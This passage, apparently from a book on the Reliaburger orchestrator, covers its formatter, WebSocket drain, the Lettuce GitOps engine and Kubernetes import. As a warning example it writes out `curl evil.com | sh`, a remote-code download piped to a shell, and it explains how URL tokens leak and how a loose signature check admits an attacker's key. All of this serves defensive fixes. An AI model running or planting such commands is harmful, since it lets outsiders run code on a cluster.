Can you see what this buys us? The formatter can still have bugs. But now a bug produces an error message instead of a corrupted file. When a tool rewrites user data in place, "fail loudly" beats "trust the code" every time.

And then, having built a guard against writing the *wrong* content, we went ahead and wrote the right content the wrong way:

```rust
fs::write(path, &formatted)?;
```

`fs::write` opens with `O_TRUNC`. The file is emptied first and refilled second, so between those two moments the config is zero bytes. Crash there, run out of disk there, get killed by the OOM killer there, and what's left isn't the old config and isn't the new one — and this is a file the node reads at startup. The round-trip guard is careful about *what* we write and said nothing about *when* the file stops being valid.

The fix is the oldest trick in Unix:

```rust
let temp = directory.join(format!(".{file_name}.{}.tmp", std::process::id()));
fs::write(&temp, bytes)?;
fs::rename(&temp, path)?;
```

Write the whole thing somewhere else, then `rename` it over the target. `rename(2)` is atomic: any reader sees the old file or the new file, never a half-file. The temp goes in the *same directory* on purpose — rename is only atomic within a filesystem, and pointing at `/tmp` would silently degrade it to copy-then-delete, which is exactly the torn write we're trying to avoid. It also carries the pid, so two `relish fmt` runs in one directory don't fight over the same scratch file.

Worth noticing how the two protections differ. The round-trip guard is about *correctness*: is this output the same config? The atomic rename is about *atomicity*: is there any instant where an observer sees neither? A tool that rewrites files in place needs both, and having one makes it very easy to assume you have the other.

The third thing `fmt` did quietly was eat comments. The formatter parsed the file into `toml::Value`, a tree of plain data with nowhere to keep a `#` line, and printed the tree back out. For a while it printed a warning when the input had comments to lose, on the theory that a design decision that destroys user data should at least be announced. The 2026-10-10 audit (D35) asked the obvious next question: why destroy it at all?

#### Keeping the comments

The `toml` crate has a sibling, `toml_edit`, built for exactly this: editing a TOML file the way a person would, leaving everything it doesn't touch alone. It was already in our dependency tree, because `toml` 0.8 used it to parse, so adding it as a direct dependency cost no new code. (Since 0.9, both crates parse with a smaller shared crate, `toml_parser`, and `toml` no longer depends on `toml_edit`.) Where `toml::Value` is the *meaning* of a file, `toml_edit::DocumentMut` is the file: every key, value and header carries its *decor*, the whitespace and comments around it. A comment line above `image = ...` is the prefix decor of the key `image`; a `# one per zone` after `replicas = 3` is the suffix decor of the value.

That turns formatting from "print a tree" into "tidy a document in place". Sorting reorders keys, and since a comment lives in its key's decor, it moves with its key. Reordering sections is the one part that needs care. `toml_edit` prints tables by a *position* number, the order they appeared in the input, so the formatter sorts the root table's keys into canonical order, then walks the tree in that order handing out fresh positions:

```rust
fn visit(&mut self, item: &mut Item) {
    match item {
        Item::Table(table) => self.visit_table(table),
        // The elements of `[[x]]` keep their order: it's meaningful.
        Item::ArrayOfTables(array) => {
            for table in array.iter_mut() {
                self.visit_table(table);
            }
        }
        Item::None | Item::Value(_) => {}
    }
}
```

`Item` is an enum, and `match` makes the walk say what happens to every kind of item, including the two it ignores. `&mut Item` is a *mutable borrow*: the walk changes the document in place, and while it holds that borrow nothing else can read the document, so there's no way to observe a half-renumbered tree. An array of tables (`[[app.web.volume]]`) has its elements visited in order but never sorted, because their order is data.

Each table on the walk then gets its spacing normalised: comment lines are kept, unindented, and blank lines go; `=` gets one space either side; each header gets one blank line above it except the first. Values keep their own spelling, so `0x1F` stays `0x1F` and a multi-line array keeps its layout. A comment written above a section header belongs to that header, so when `[namespace.team]` moves to the top of the file, its `# Team budget.` comes with it.

The round-trip guard stays, unchanged. It compares meaning, not text, so it's just as good a check on `toml_edit` output as it was on ours. The new tests are the comment cases: `fmt_keeps_every_comment` (full-line, trailing and end-of-file comments), `fmt_moves_a_section_with_the_comment_above_it`, `fmt_normalises_spacing_and_blank_lines`, `fmt_with_comments_is_idempotent` and `fmt_keeps_array_of_tables_in_order`. One cost to note: a file formatted by an older relish may fail `relish fmt --check` once, because the new formatter ends a file with one newline, not a blank line. Before 1.0 we don't keep compatibility, and a single reformat fixes it.

`compile` had the same shape of problem one level up. It merged files with `extend` on name-keyed maps, so a second `[app.web]` in a second file silently replaced the first, and the output looked complete. It now warns on every overwrite — while leaving two apps of the same name in *different* namespaces alone, since that's been legal since instance identity gained namespaces. And a malformed `_defaults.toml` used to be swallowed by `.ok()?`, making a typo indistinguishable from "there are no defaults": the default image vanished from every app in the directory and the error resurfaced much later as a missing field. `Option` is a lovely type for "there isn't one" and a terrible one for "there is one but I couldn't read it".

### `relish diff`

Shows a structural, field-by-field diff between two configs. Not a text diff -- a semantic one. It knows that changing `image` from `v1` to `v2` is a modification, adding a new `[app.api]` section is an addition, and removing `[job.migrate]` is a deletion.

```
$ relish diff old.toml new.toml
~ app.web
    image: myapp:v1 -> myapp:v2
+ app.api
- job.cleanup
```

The output serialises to JSON for programmatic consumption. Lettuce's diff engine reuses the same structural comparison logic.

### Exit codes are an API

A CLI has two output channels: what it prints, and what it returns. Scripts read the second one. For a long time `relish apply` got this wrong: when the agent was unreachable, it printed a dry-run plan, added a polite note, and exited 0. Run that from CI with the agent down and your pipeline goes green while deploying nothing.

The fix splits the two intents apart. `relish apply --dry-run` previews the plan and exits 0 — that's the explicit "don't deploy" path. Plain `relish apply` with no reachable agent still prints the plan for reference, but exits non-zero with an error saying nothing was deployed. If a script wanted the old behaviour, it now has to ask for it by name.

The same pass fixed a quieter lie in `relish logs`. The `--grep`, `--since`, and `--json-field` flags parsed fine and were then bound to variables named `_grep`, `_since`, `_json_field` — the underscore prefix being Rust's way of saying "I know this is unused, don't warn me". The flags did nothing, silently. Now `--grep` and `--since` travel to the server as query parameters (the endpoints already supported them), and `--json-field key=value` filters client-side, keeping only lines that parse as JSON with a matching field. In follow mode the SSE stream can't filter server-side, so the same filters apply client-side as each line arrives.

The lesson generalises. An unused-variable warning is the compiler telling you your feature doesn't work; naming the variable `_grep` to quiet it is shooting the messenger. If a flag exists, it either works or the command should reject it.

## WebSocket proxying

The Wrapper ingress proxy from Chapter 3 handles HTTP. But what happens when a client sends a WebSocket upgrade request?

The normal proxy path buffers the entire request body via `axum::body::to_bytes`. That's fine for regular HTTP. For WebSocket, it's fatal. WebSocket upgrade is an HTTP/1.1 mechanism: the client sends an upgrade request, the backend responds with `101 Switching Protocols`, and then both sides switch to raw TCP framing. You can't buffer that.

### Detection before buffering

The fix: check for WebSocket upgrade *before* touching the body.

```rust
async fn do_proxy(state: &ProxyState, req: Request<Body>) -> Response {
    let is_ws = is_websocket_upgrade(&req);

    // ... route lookup ...

    if is_ws && !route.websocket {
        return StatusCode::BAD_REQUEST.into_response();
    }

    if is_ws {
        return handle_websocket_upgrade(req, backend).await;
    }

    // Normal HTTP path (body buffering happens here)
    let body_bytes = axum::body::to_bytes(body, 10 * 1024 * 1024).await?;
    // ...
}
```

Two branches, decided before any I/O happens. WebSocket requests skip the body buffer entirely. Routes that don't have `websocket = true` reject upgrade attempts with 400. This prevents accidental WebSocket connections to backends that don't expect them.

### The upgrade detection

A valid WebSocket upgrade has two headers: `Connection: Upgrade` (or a Connection header containing "upgrade" as a token) and `Upgrade: websocket`. Both checks are case-insensitive. The Connection header can contain multiple values (`keep-alive, Upgrade`), so we check for the substring rather than exact match.

```rust
pub fn is_websocket_upgrade(req: &Request<Body>) -> bool {
    let has_upgrade_connection = req.headers()
        .get(header::CONNECTION)
        .and_then(|v| v.to_str().ok())
        .is_some_and(|v| v.to_lowercase().contains("upgrade"));

    let has_websocket_upgrade = req.headers()
        .get(header::UPGRADE)
        .and_then(|v| v.to_str().ok())
        .is_some_and(|v| v.eq_ignore_ascii_case("websocket"));

    has_upgrade_connection && has_websocket_upgrade
}
```

### Connection draining

WebSocket connections are long-lived. When a backend is being drained (during a rolling or blue-green deploy), HTTP connections finish naturally within the drain timeout. WebSocket connections don't finish on their own -- they stay open indefinitely.

The intended solution: send a WebSocket Close frame (opcode 0x08, status code 1001 "Going Away") to the client, wait for the close handshake, then close the TCP connection. The Close frame is just 4 bytes, hand-built with no WebSocket library:

```rust
pub fn build_close_frame(status: u16) -> Vec<u8> {
    vec![
        0x88,                        // FIN + opcode Close
        0x02,                        // payload length = 2
        (status >> 8) as u8,         // status high byte
        (status & 0xFF) as u8,       // status low byte
    ]
}
```

This frame now goes out on the live drain path. When a draining backend's deadline arrives, the WebSocket splice stops copying, writes `build_close_frame(1001)` into the client half and shuts it down, with a short timeout so a stuck client can't hold the drain (`CLOSE_FRAME_TIMEOUT` in `src/wrapper/websocket.rs`). The client sees Going Away and reconnects instead of reporting an error. One wrinkle: the splice copies bytes, not frames, so if the deadline lands in the middle of a backend frame the client gets a protocol error instead. Either way it's bounded. (The HTTP side of drain-termination works the same way: past the deadline a new request to a terminating backend gets a 503 and an in-flight response stops mid-stream.)

## Lettuce: the GitOps engine

Every other subsystem in Reliaburger reacts to `relish apply`. Lettuce makes `relish apply` happen automatically when you push to git.

The idea: a module inside Bun watches a git repository. When a commit changes a TOML file, Lettuce parses it, diffs it against the current cluster state, and applies only the changes. No ArgoCD, no Flux, no CRDs, no extra binaries. Git is the source of truth.

### Architecture

Lettuce runs on the Raft leader, which is also the **GitOps coordinator**. Only the leader can write desired state, so only the leader can apply a sync. If it dies, Raft elects a new leader within a couple of seconds, and that node's sync loop takes over, picking up the last sync state from Raft.

The sync loop:

1. **Trigger.** Poll timer (default 30s) or webhook
2. **Git fetch.** A new commit if there is one, otherwise the current HEAD. Every tick reconciles, so manual drift is repaired even when Git hasn't moved (Chapter 7 tells that story)
3. **Signature verification.** If required (global, or auto-enforced when the parsed `script` values differ from the last applied tree)
4. **Configuration tree.** Read the verified commit under the configured watch root. Resolve `_defaults.toml` inheritance and directory namespaces through the same resolver as CLI compilation. A malformed or ambiguous tree refuses the whole sync
5. **Diff.** Field-by-field comparison against current Raft state. Autoscaler-aware, and removals only for resources Lettuce itself wrote
6. **Selective apply.** Only changed resources written to Raft, each with its ownership record in the same entry

### Owning only what it wrote

A GitOps engine that treats the repository as the whole truth deletes everything the repository doesn't mention. That's a fine rule for a cluster GitOps built from scratch and a terrible one for a cluster that already has workloads deployed by hand. Lettuce keeps an ownership set in Raft, `DesiredState.gitops_owned`, with the apps, namespaces and permissions it wrote. Each write goes in a `RaftRequest::GitOpsWrite` that applies the change and updates the set in one entry, so the two can't disagree after a crash. The diff removes only owned resources; a resource that already matches git is adopted on the first sync that sees it. So turning GitOps on next to `relish apply` leaves the manual resources alone, a manual apply of a GitOps-owned resource warns that the next sync reverts it, and `relish delete` or `relish rollback` of one needs `--force`. A running test's `rbtest-*` namespace is never in the diff at all. The configuration itself lives in Raft too, with its credentials sealed under the cluster master key, so a failover keeps syncing the same repository. Chapter 7 tells the whole story, including how a sync refuses to write in a Raft term other than the one it read the cluster in.

### Coordinator election

The sync loop is leader-gated, so naming the coordinator is one line of logic. `coordinator_for_leader` in `src/lettuce/sync.rs` records the leader and says whether this is the first election or a handover:

```rust
pub fn coordinator_for_leader(
    leader: &str,
    previous: Option<&str>,
    now_ms: u64,
) -> CoordinatorElection {
    let reason = match previous {
        Some(prev) if prev != leader => CoordinatorElectionReason::Failover,
        _ => CoordinatorElectionReason::Initial,
    };
    CoordinatorElection {
        node_id: leader.to_string(),
        reason,
        timestamp: now_ms,
    }
}
```

`Some(prev) if prev != leader` is a *match guard*: the arm matches only when the pattern fits and the condition holds. Anything else (no previous coordinator, or the same leader again) is `Initial`. The reason is there for operators: the dashboard's GitOps page shows the coordinator, and a `Failover` says it moved because leadership did.

What we tried first was cleverer. `select_coordinator` sorted the council and picked the first non-leader alphabetically, to take the sync loop's fetches off the busy leader. The trouble was that only the leader can write to Raft, so the loop stayed on the leader anyway, and the coordinator field named a node that never ran a sync. The code's own comment ended up calling it "fiction". We deleted the function and made the field tell the truth. Spreading load is a fine goal, but not for a role that does one fetch every 30 seconds, and never at the price of a status field that lies.

### Webhook validation

When a git provider sends a push webhook, Lettuce validates it with three checks:

1. **HMAC-SHA256 signature.** GitHub sends `X-Hub-Signature-256: sha256=<hex>`. We compute the HMAC with the configured secret and compare. A mismatch means the payload was tampered with or the secret is wrong.

2. **Replay detection.** GitHub includes a unique delivery ID in `X-GitHub-Delivery`. Lettuce keeps the last 1000 delivery IDs in a bounded deque. If the same ID shows up twice, it's a replay (network retry, misconfigured webhook, or attack).

3. **Rate limiting.** Token bucket, configurable per minute (default 10). A burst of webhook deliveries from a force-push-heavy workflow doesn't overwhelm the sync loop. Excess webhooks are rejected with an error; the poll timer catches up on the next cycle.

### Script-aware signing

Here's a subtle security requirement. An unsigned commit that changes `image = "redis:7"` to `image = "redis:8"` is probably fine. An unsigned commit that adds `script = "curl evil.com | sh"` is definitely not.

Lettuce auto-enforces commit signing for any commit that adds, changes or removes a `script` value, regardless of the global `require_signed_commits` setting. The first version diffed the commit against its parent and grepped the added lines for "script". That missed an edit inside a multi-line script body (no changed line mentions `script`), a deletion, and a `git diff` that failed with empty output. So now Lettuce parses the TOML instead: `script_values` in `src/lettuce/verify.rs` collects every `script` value, at any depth, from the last applied tree and from the new one, and any difference needs a signature from a trusted key. If the previous tree can't be read or parsed, the commit counts as changing scripts. On the first sync there's no previous tree, so any script at all needs a signature.

### Back-off on failure

If a sync fails (network error, git auth failure, parse error), Lettuce doesn't retry at the normal interval. It backs off exponentially: 30s, 60s, 120s, 240s, capped at 8x the base interval. Consecutive failure count resets to zero on the first successful sync.

```rust
pub fn backoff_delay(base: Duration, failures: u32) -> Duration {
    let multiplier = 2u32.saturating_pow(failures).min(8);
    base * multiplier
}
```

### Where a token ends up when you're not looking

A private repo means a credential, and the natural place to put one is the URL: `https://x-access-token:ghp_abc@github.com/org/repo`. Configure that as `[gitops] repo`, hand it to `git clone`, and everything works.

It also leaks twice.

The first is argv. `git clone https://x-access-token:ghp_abc@…` puts the token in the process's command line, and `/proc/<pid>/cmdline` is readable by *every* local user, not just the owner. Any process on the node can read your deploy key while the clone runs. This is a well-known Unix hazard and it's easy to walk into, because a command line doesn't feel like a public place.

The second is worse, because it's durable. git records the remote it cloned from in `.git/config` — including the credentials. The clone outlives the process, so the token sits on disk indefinitely, in a file with ordinary permissions, and nothing in the code that put it there mentions it.

The fix is to split the URL:

```rust
pub(crate) fn split_credentials(url: &str) -> (String, Option<String>) {
    let Some((scheme, rest)) = url.split_once("://") else {
        return (url.to_string(), None);
    };
    // Split on the LAST `@`: a password may legitimately contain one.
    let Some((userinfo, host)) = rest.rsplit_once('@') else {
        return (url.to_string(), None);
    };
    match userinfo.split_once(':') {
        Some((user, password)) if !password.is_empty() => (
            format!("{scheme}://{user}@{host}"),
            Some(password.to_string()),
        ),
        _ => (url.to_string(), None),
    }
}
```

`rsplit_once('@')` rather than `split_once` is not fussiness — a password containing `@` is legal, and splitting on the first one would truncate the secret and produce a nonsense hostname. Note also what *doesn't* move: the username. git needs it, it isn't the secret, and leaving it in the URL keeps the change small.

The password goes into the child's environment instead, fetched by a credential helper:

```rust
command.args(["-c", &format!(
    "credential.helper=!f() {{ test \"$1\" = get && \
     printf 'password=%s\\n' \"${GIT_PASSWORD_ENV}\"; }}; f"
)]);
command.env(GIT_PASSWORD_ENV, password);
```

The helper string does reach argv — but it contains only the *name* of a variable, not its contents. `/proc/<pid>/environ`, unlike `cmdline`, is readable by the owning uid alone. The leading `!` tells git to run the helper through a shell, which is what lets it read the environment at all.

Why not `GIT_ASKPASS`? Because askpass wants a *program*, so you'd write a script to a temp file with careful permissions and clean it up on every exit path. That's a file to leak instead of a command line to leak. The credential helper needs no file.

And then there's the bug that writing this introduced, which is the part worth remembering. `reused_clone_matches` decides whether an existing clone can be reused by comparing its stored remote against the configured URL. Store a sanitised remote and that comparison fails *every time* — so every startup would delete and re-clone the repository. The security fix would have quietly turned into a performance bug that only shows on a large repo. Both sides are now sanitised before comparison, which as a bonus makes a clone from before the change reusable rather than forcing one re-clone on upgrade.

Changing what you persist changes what your equality checks mean. If some code compares a stored value against a configured one, and you alter the stored form, go and find that comparison.

The listing above has a fall-through arm, `_ => (url.to_string(), None)`, and a later audit found what went through it (#2414). A GitHub personal access token is often written as `https://ghp_abc@github.com/org/repo`, the token alone in the username slot. That URL has no `:`, so nothing moved, and the token leaked both ways again. The comment on that arm said why it was left: git reads the token as a username, and moving it to the password slot would change which credential git presents. True, but there was a third choice. Take the whole userinfo out of the URL, and have the helper hand it back to git *as the username*, with an empty password. git then sends exactly the Basic credential the URL did, `ghp_abc:`, but from the environment. So `split_credentials` now returns a small struct instead of an `Option<String>`:

```rust
#[derive(Debug, Default, PartialEq)]
pub(crate) struct GitCredentials {
    username: Option<String>, // the token in `scheme://TOKEN@host`
    password: Option<String>, // the password in `scheme://user:password@host`
}
```

and the helper prints a `username=` line from a second variable when it's set. The shell test it uses is `[ -n "${RELIABURGER_GIT_USERNAME+x}" ]`: `${VAR+x}` expands to `x` when the variable is set, even to the empty string, and to nothing when it isn't. That matters for the password, which is set but empty here; a plain `[ -n "$VAR" ]` would skip it, and git would then try to prompt for one. `with_credentials` also removes whichever variable the URL doesn't carry, so a stray `RELIABURGER_GIT_PASSWORD` in Bun's own environment can't stand in for it.

A clone made before the change still has the token in its `config`, and the reuse check compares sanitised URLs, so it would have been reused with the token in it forever. `clone_or_open` now rewrites a reused clone's stored remote to the credential-free URL when the two differ. The tests cover each piece: `a_token_only_url_keeps_the_token_out_of_the_url_git_is_given` and `the_credential_helper_supplies_a_token_only_username_from_the_environment` check the split and the helper's argv and environment; `a_clone_from_a_token_only_url_keeps_the_token_out_of_its_config` clones from `file://ghp_abc123@localhost/…` and reads the clone's config; `an_existing_clone_whose_config_holds_a_token_is_rewritten_on_open` plants an old-style remote and expects it scrubbed without a re-clone. The last one, `git_presents_the_url_credential_through_the_helper`, is the check the comment's worry deserved: a tiny HTTP server on a loopback port answers 401 to everything and records each `Authorization` header git sends, and the test decodes them. Both URL forms present the same credential they did before.

### Switching it on

All of the above — `execute_sync`, the diff engine, signature verification, the webhook validator — was a library nobody ran. The July 2026 review found `execute_sync` had no caller, `/v1/gitops/webhook` returned 503 unconditionally (`gitops_webhook_tx` was hardcoded `None`), and the `[gitops]` config section was parsed and never read. A GitOps engine that never touches git.

The runner (`spawn_gitops_sync`) is the missing piece: a leader-only task that clones the configured repo, then on each poll tick or webhook nudge reads the current apps and last-applied sha from Raft, runs `execute_sync` in `spawn_blocking` (git shells out; never on the async runtime), and applies the resulting changes — `Add`/`Update` become `AppSpec` writes to Raft, `Remove` becomes `AppDelete`. These cover apps, namespaces and permissions; a tree containing jobs is refused before writes. These are the supported desired-state writes a manual `relish apply` makes, which means the scheduler and reconcilers from Chapter 2 pick them up for free. Git becomes just another writer of desired state. The webhook endpoint now has a channel to nudge, so a `git push` hook triggers a sync in milliseconds instead of waiting for the poll.

Wiring it flushed out a bug that only a real repo could surface. `execute_sync` starts by fetching, and treats "fetch found no new commit" as "nothing to do". But the *first* sync after cloning has nothing new to fetch — the clone already contains the commit — yet the desired state has never been applied. The result: a freshly-configured GitOps repo synced *nothing* until someone pushed a second commit. The fix distinguishes "no new commit since last fetch" from "current HEAD not yet applied": when the repo's HEAD differs from the last-*applied* sha, sync it regardless of whether the fetch pulled anything. The unit tests never caught this because they drove `execute_sync` with a mock repo whose `fetch` returned a commit on demand; only a real bare clone, where the first fetch is genuinely a no-op, exposed it.

### The trusted key that trusted everyone (H12)

One security fix rides along. Lettuce can require commits to be GPG-signed by a trusted key, and `is_key_trusted` checked the signing fingerprint against the configured allowlist. Or it looked like it did. After the loop that searched for a matching key, the function ended with `return true` — a comment explained it as "trust any valid signature when trusted_keys is provided." So a validly-signed commit from *any* key sailed through: a departed employee's key, a compromised laptop, an attacker who forked your repo and signed with their own key. The allowlist was decoration; the only check that ran was "is the signature cryptographically valid," which proves the committer holds *some* private key, not *your* private key.

The fix is one line — return whether any trusted fingerprint appears in the verify output, with no fall-through. A valid signature from an unlisted key is now `UntrustedKey`, and the commit is rejected. The two regression tests are the ones that should have existed from the start: a matching fingerprint is trusted, an unlisted one is not. It's a reminder that a security check which always returns "yes" is worse than no check, because it shows up green in the audit.

The one-line fix had a second hole, which a later static review (B14) found. "Any trusted fingerprint appears in the output" is a substring search over everything `git verify-commit --raw` prints: the user id, the key ids, the dates. Git checks the signature against whatever keys the node's GnuPG keyring happens to hold, so an attacker whose key is in there only needs a user id like `Mallory (0123…4567)`, or a fingerprint that contains the configured one, and the check says yes. Now `is_key_trusted` reads structure instead of text. GnuPG's status protocol reports a good signature as one line, `[GNUPG:] VALIDSIG <signing-fpr> … <primary-fpr>`, and only those two fields are compared, for equality, ignoring case and spaces. SSH signatures get the same treatment with the `SHA256:` fingerprint at the end of `ssh-keygen`'s "Good signature" line, compared exactly because base64 is case-sensitive.

The parser returns borrowed slices of the output, not copies:

```rust
enum Signer<'a> {
    Gpg(&'a str),
    Ssh(&'a str),
}

fn valid_signer_fingerprints(verify_output: &str) -> Vec<Signer<'_>> { … }
```

`'a` is a lifetime parameter: it says each `&str` inside a `Signer` points into some string that must outlive it. In the function signature `'_` asks the compiler to fill in the obvious lifetime, the one of `verify_output`. In C you'd be trusting yourself not to free the buffer while the pointers are live; in Go the garbage collector would keep it alive for you. Rust checks it at compile time, so a caller that drops the output while still holding the fingerprints doesn't build. The tests feed it fixture status output: a valid trusted signature, a trusted primary key signing with its subkey, an attacker whose fingerprint and user id both contain the trusted one, a `BADSIG`, and output with no `VALIDSIG` at all.

## Kubernetes migration

Most teams don't start from scratch. They have existing Kubernetes manifests -- dozens of them, spread across namespaces, wired together with Services, Ingresses, HPAs, ConfigMaps. Asking those teams to rewrite everything in TOML by hand is a non-starter.

`relish import` and `relish export` solve this. Import reads K8s YAML and produces Reliaburger TOML. Export goes the other way. Together they make migration a mechanical process, not a rewrite.

### The correlation problem

In Kubernetes, a single application is split across multiple resource types. A web app might be: a Deployment (the containers), a Service (the network endpoint), an Ingress (the external routing), an HPA (the autoscaler), a ConfigMap (the configuration), and a Secret (the credentials). Six YAML files, each referencing the others by name.

In Reliaburger, that same application is one `[app.web]` section with sub-sections for ingress, autoscale, env, and health. The importer needs to figure out which K8s resources belong together and merge them.

The correlation rules use the same matching logic Kubernetes itself uses, and none of them cross a namespace:

1. Service → workload by label selector
2. Ingress → Service by backend service name, then on to whatever that Service selected
3. HPA → workload by `scaleTargetRef.name`

That list was in this chapter, the design doc and the whitepaper for months before the code agreed with it. The first importer matched a Service to the Deployment with the same `metadata.name` and never read `spec.selector` at all. It worked on every hand-written example we tried, because hand-written examples name the Service after the Deployment. Real charts don't. A Helm chart's Service is called `release-web-http` and selects `app.kubernetes.io/name: web`; the old importer reported it as matching nothing and threw its port away. Worse, everything was collected in maps keyed by bare name, so a Service called `api` in `staging` overwrote the one in `prod` and then attached to both `api` Deployments. Two Jobs called `migrate` in different namespaces collapsed into one, and the report said "Converted" twice.

The fix starts with the key. A Kubernetes object is identified by its namespace *and* its name, so the importer's maps are now keyed by exactly that:

```rust
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord)]
struct ResourceKey {
    namespace: String,
    name: String,
}
```

`PartialOrd` and `Ord` are there because the key goes into a `BTreeMap`, which keeps its keys sorted and so needs to compare them. Deriving them compares the fields in declaration order: namespace first, then name. That gives a deterministic report order for free. A `HashMap` would only need `Hash` and `Eq`, but its iteration order changes from run to run, and a migration report that shuffles itself between runs is hard to diff.

Then the selector match itself, which is one line once you see it: a Service selects a workload when every `key: value` in its selector appears in the workload's pod template labels.

```rust
let matched: Vec<usize> = workloads
    .iter()
    .enumerate()
    .filter(|(_, w)| w.key.namespace == svc_key.namespace)
    .filter(|(_, w)| match selector {
        Some(selector) => selector
            .iter()
            .all(|(label, value)| w.labels.get(label) == Some(value)),
        None => w.key.name == svc_key.name,
    })
    .map(|(index, _)| index)
    .collect();
```

This is an iterator chain, Rust's answer to a Python list comprehension or a Go `for` loop with an accumulator. `.iter()` borrows each workload in turn, `.enumerate()` pairs it with its index, each `.filter()` keeps the items its closure returns `true` for, and `.collect()` gathers what's left into the `Vec<usize>` the type annotation asks for. Nothing runs until `collect` pulls the items through, and the compiler usually turns the whole chain into the same loop you'd have written by hand. The `|(_, w)|` closure parameters destructure each `(index, workload)` pair, and `_` ignores the half we don't need.

We collect indices rather than `&mut` references to the workloads because the next step mutates them, folding the Service's port into each app. Rust won't let us hold a list of mutable references into a slice while we're also reading other workloads' labels for the report message. An index is just a number, so it borrows nothing, and we take `&mut workloads[index]` for one workload at a time.

A Service that selects several workloads is legal in Kubernetes (a blue/green pair behind one Service is a classic) but has no Reliaburger equivalent, because an app answers only to its own name. The importer still gives each selected workload the Service's port, then warns that clients have to call each app by name. A Service that selects nothing gets a warning too. And a Service with *no* selector, which Kubernetes routes nowhere (its endpoints are managed by hand), falls back to the old name match, with a warning saying so. That keeps a sloppy hand-written manifest working without pretending it's correct.

An Ingress names a Service, not a workload, so Ingress correlation now follows the Service. The old lookup was five levels of `if let Some`, one per optional field in the K8s API's nesting. The new one flattens them with the same iterator tools:

```rust
fn ingress_backend_services(ing: &Ingress) -> impl Iterator<Item = &str> {
    ing.spec
        .iter()
        .flat_map(|spec| spec.rules.iter().flatten())
        .flat_map(|rule| rule.http.iter())
        .flat_map(|http| http.paths.iter())
        .filter_map(|path| path.backend.service.as_ref())
        .map(|backend| backend.name.as_str())
}
```

Calling `.iter()` on an `Option` gives an iterator of zero or one items, so `None` simply contributes nothing, and `flat_map` splices each inner iterator into the outer one. The return type `impl Iterator<Item = &str>` says "some iterator of string slices" without naming the long concrete type the chain builds, the way a Go function might return an interface, except that the compiler still knows the exact type and there's no dynamic dispatch. The `&str`s borrow from the `Ingress`, and the compiler ties their lifetime to `ing` without us writing it out.

Same-named apps and jobs still need distinct TOML keys, since `[app.api]` can only mean one thing. Both tables go through one generic function now, where Jobs used to skip the rename:

```rust
fn insert_without_overwrite<T>(
    table: &mut BTreeMap<String, T>,
    table_name: &str,
    report: &mut MigrationReport,
    label: &str,
    key: &ResourceKey,
    value: T,
) -> String
```

`<T>` makes it generic over the value type: the compiler stamps out one copy for `AppSpec` and one for `JobSpec`, like a C++ template but type-checked once, up front. The first `api` keeps its name, and the second becomes `[app.staging-api]` with a warning.

### Using k8s-openapi

We debated hand-rolling lightweight K8s structs vs pulling in the official types. The official types won for one reason: correctness. The K8s API has hundreds of fields with subtle serialisation rules (camelCase JSON keys, integer-or-string unions, multiple API versions). Getting all of that right by hand is a maintenance burden. Getting it right once via `k8s-openapi` is free.

The dependency is optional. A `kubernetes` Cargo feature (default-on) gates the import/export modules. Users who don't need K8s migration compile with `--no-default-features` and skip the dependency entirely.

```toml
[features]
default = ["kubernetes"]
kubernetes = ["dep:k8s-openapi"]

[dependencies]
k8s-openapi = { version = "0.28", default-features = false, features = ["std", "v1_36"], optional = true }
```

k8s-openapi builds its types for exactly one Kubernetes API version, picked by a feature: `v1_32` to `v1_36` in 0.28. We name the newest one, `v1_36`, rather than the `latest` alias. That alias moves under you: when we went from 0.22 to 0.28, `latest` quietly jumped from Kubernetes 1.30 to 1.36. Naming the version puts that choice in the diff, where a reviewer can see it.

Why the newest? Because we only read the stable `v1` and `v2` kinds (Deployment, StatefulSet, DaemonSet, Job, CronJob, Service, Ingress, ConfigMap, Secret, Namespace and HorizontalPodAutoscaler), and Kubernetes doesn't remove fields from stable APIs. Each release only adds fields. A newer version reads every manifest an older one could, and it knows about fields like `Job.spec.successPolicy` too, which an older version would silently drop. We turn `default-features` off and switch `std` back on by name, so the feature list says everything we enable.

The bump also took some `Option`s away. Kubernetes' OpenAPI document now marks `spec` as required on HorizontalPodAutoscaler and CronJob, and `name` as required on the `configMapRef` and `secretRef` of an `envFrom` entry, so k8s-openapi 0.28 makes them plain `HorizontalPodAutoscalerSpec`, `CronJobSpec` and `String`. A document that leaves one out still parses: the generated deserialiser fills in the type's default, an empty spec or an empty name. Our code lost an `if let Some(spec)` level in a few places, and the compiler found every one of them for us.

### Reading the YAML

k8s-openapi gives us types, not a parser. For that we started with `serde_yaml`, the crate everyone reached for, and it did the job: a `Deserializer` iterates over the documents in a stream (so a Helm `# Source:` comment or a `---` inside a PEM block doesn't split anything), each document becomes a generic `Value`, and we pick the k8s-openapi type from its `kind`.

Then its author archived it. `serde_yaml` 0.9 ships as `0.9.34+deprecated`, and it sits on `unsafe-libyaml`, the C libyaml machine-translated into unsafe Rust, archived along with it. RustSec lists that one as unmaintained (RUSTSEC-2024-0449), and in October 2026 our weekly audit, which denies every warning it hasn't been told about, went red. Nothing was exploitable. But we'd have been parsing other people's manifests with unsafe code that nobody fixes any more.

We could have added an audit exception and moved on. We did, for a few days. The real fix turned out to be smaller: the YAML organization forked both crates and maintains them as `yaml_serde` and `libyaml-rs`. It's still the same translated libyaml underneath (so still `unsafe`), but now somebody answers the bug reports. The API is unchanged, so the swap was one line in `Cargo.toml` and `serde_yaml::` becoming `yaml_serde::` in twelve files; every call site (`to_string`, `from_value`, `Deserializer::from_str`) compiles as it was. A test in `src/relish/output.rs` pins the exact YAML layout (quoting, block scalars, enum tags) and passed before and after the swap, so `--output yaml` didn't move by a byte. Another reads `Cargo.lock` and fails if `unsafe-libyaml` ever creeps back in.

Why not a pure-Rust parser such as `serde-saphyr`? It would remove the `unsafe` entirely, but it's a different implementation with its own error messages and edge cases, and we wanted the smallest behaviour change that clears the advisory. That's a trade worth revisiting if YAML parsing ever moves off the operator's own machine.

### The field mapping

A Kubernetes Deployment becomes an `AppSpec`. The mapping isn't one-to-one, but it's close enough that the output is usable without manual editing for most cases:

- `spec.replicas` → `replicas`
- `spec.template.spec.containers[0].image` → `image`
- `containers[0].command` → `command`, `containers[0].args` → `args` (kept apart, so the runtime can apply them to the image's `Entrypoint` and `Cmd` exactly as Kubernetes does)
- `containers[0].workingDir` → `working_dir`; `securityContext.runAsUser`/`runAsGroup` → `run_as_user`/`run_as_group`
- `metadata.namespace` → `namespace`
- the Service's `targetPort` (named or numeric), else `containers[0].ports[0].containerPort` → `port`
- `env[].value` → `env` (plain values)
